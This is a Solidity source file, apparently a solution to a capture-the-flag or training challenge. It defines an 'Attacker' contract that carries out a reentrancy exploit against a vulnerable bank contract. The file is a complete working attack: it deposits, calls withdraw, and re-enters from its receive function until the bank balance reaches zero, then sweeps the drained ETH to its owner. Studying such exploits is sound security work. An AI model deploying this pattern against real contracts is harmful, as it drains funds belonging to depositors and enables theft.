// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IVulnBank {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
}

contract Attacker {
    IVulnBank public immutable bank;
    address public immutable owner;
    uint256 public unit;

    constructor(address _bank) {
        bank = IVulnBank(_bank);
        owner = msg.sender;
    }

    // Deposit `msg.value` then kick off the reentrancy cascade.
    function attack() external payable {
        require(msg.sender == owner, "not owner");
        unit = msg.value;
        bank.deposit{value: msg.value}();
        bank.withdraw(unit);
    }

    // Re-enter on every incoming ETH. Withdraw min(unit, bank balance)
    // so the final send lands the bank on exactly 0 for any seed.
    receive() external payable {
        uint256 bal = address(bank).balance;
        if (bal == 0) return;
        uint256 amt = bal < unit ? bal : unit;
        bank.withdraw(amt);
    }

    // Recover everything this contract drained back to the player EOA.
    function sweep() external {
        (bool ok, ) = payable(owner).call{value: address(this).balance}("");
        require(ok, "sweep failed");
    }
}
